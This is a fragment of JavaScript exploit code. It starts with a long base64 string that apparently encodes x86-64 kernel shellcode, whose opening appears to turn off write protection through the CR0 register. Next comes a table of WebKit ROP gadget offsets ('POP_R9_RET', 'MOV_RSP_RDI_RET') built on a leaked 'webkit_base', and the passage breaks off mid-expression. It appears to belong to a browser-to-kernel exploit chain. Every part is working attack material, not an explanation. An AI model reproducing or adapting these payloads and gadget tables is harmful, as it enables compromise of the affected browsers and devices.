        'uYIAAMAPMkjB4iCJwEgJwkiNikD+//8PIMBIJf///v8PIsC46wQAAL7rBAAAv5Dp//9BuOsAAABmiYFTTB4AuOsEAABBuesAAABBuusAAABmiYEMyTUAQbvrAAAAuJDp//9IgcJhGAcAZomxY0weAGaJuYNMHgBmRImBBD9iAMaBzQoAAOvGgV3dLQDrxoGh3S0A68aBHd4tAOvGgWHeLQDrxoEN4C0A68aBveQtAOvGgY3lLQDrZkSJie9HYgDHgZAEAAAAAAAAxoHCBAAA62ZEiZG5BAAAZkSJmbUEAADGgbYUQwDrZomBFEceAMeByEweAJDpPAHHgeCMCABIMcDDxoGKYhUAN8aBjWIVADfHgXAZEAECAAAASImReBkQAceBnBkQAQEAAAAPIMBIDQAAAQAPIsAxwMM=',

      wk_expm1_builtin: 0x2193f40,

      get wk_POP_R9_RET() {
        return webkit_base.add(0x6403b1);
      },
      get wk_POP_R12_RET() {
        return webkit_base.add(0x90d813);
      },
      get wk_MOV_RSP_RDI_RET() {
        return webkit_base.
